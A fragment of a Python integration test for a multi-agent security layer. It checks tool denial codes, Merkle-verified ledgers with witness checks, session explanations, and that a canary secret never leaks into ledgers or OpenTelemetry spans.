        st_ok, draft_body = await lead.delegate_write_draft(
            clean_sess, writer, title="Cross-Service Brief"
        )
        assert st_ok == 200
        assert draft_body["published"] is True

        st_deny, deny_body = await writer.handle_http_request("POST", "/guarded-deny")
        assert st_deny == 403
        assert deny_body["error"] == "CAPABILITY_UNAVAILABLE"
        assert deny_body["denial_code"] == "TOOL_UNCLASSIFIED"
    finally:
        await lead.aclose()
        await writer.aclose()

    verify_sqlite_ledger(lead_db, trust_json, forbidden_substrings=(emu_mod.CANARY_SECRET,))
    tb_path = keys_dir / "trust_bundle.json"
    for primary_db, peer_db in ((writer_db, lead_db), (lead_db, writer_db)):
        report, exit_code = verify_ledger_files(
            ledger_path=primary_db,
            trust_bundle_path=tb_path,
            witness_paths=[peer_db],
        )
        assert exit_code == 0
        assert report["merkle_verified"] is True
        assert all(w["verified"] is True for w in report["witness_checks"])

    explained, exp_code = explain_session(
        ledger_path=lead_db,
        session_id="sess-res-09-trifecta",
        trust_bundle_path=tb_path,
    )
    assert exp_code == 0
    assert explained["causal_summary"]["denial_code"] == "LETHAL_TRIFECTA_BLOCK"
    assert explained["causal_summary"]["locked_coi_groups"] == {"clients": "Client_A"}
    assert emu_mod.CANARY_SECRET not in json.dumps(explained)

    assert telemetry_capture.spans
    seen_denial_codes: set[str] = set()
    for sp in telemetry_capture.spans:
        sp_attrs = dict(sp.attributes or {})
        for key in MANDATORY_SPAN_ATTRIBUTES:
            assert key in sp_attrs
        assert emu_mod.CANARY_SECRET not in json.dumps(sp_attrs, default=str)
        for ev in getattr(sp, "events", ()) or ():
            assert emu_mod.CANARY_SECRET not in str(getattr(ev, "name", ""))
            ev_attrs = dict(getattr(ev, "attributes", None) or {})
            assert emu_mod.CANARY_SECRET not in json.dumps(ev_attrs, default=str)
        code_val = sp_attrs.get("kest.denial_code")
        if isinstance(code_val, str) and code_val:
            seen_denial_codes.add(code_val)

    for expected_code in (
        DenialCode.LETHAL_TRIFECTA_BLOCK.value,
        DenialCode.POST_RESPONSE_ZONE_VIOLATION.value,
        DenialCode.SESSION_LOCKED.value,
        DenialCode.UPWARD_TAINT_REJECTED.value,
        DenialCode.TOOL_UNCLASSIFIED.value,
    ):
        assert expected_code in seen_denial_codes, f"Missing OTel span for {expected_code}"
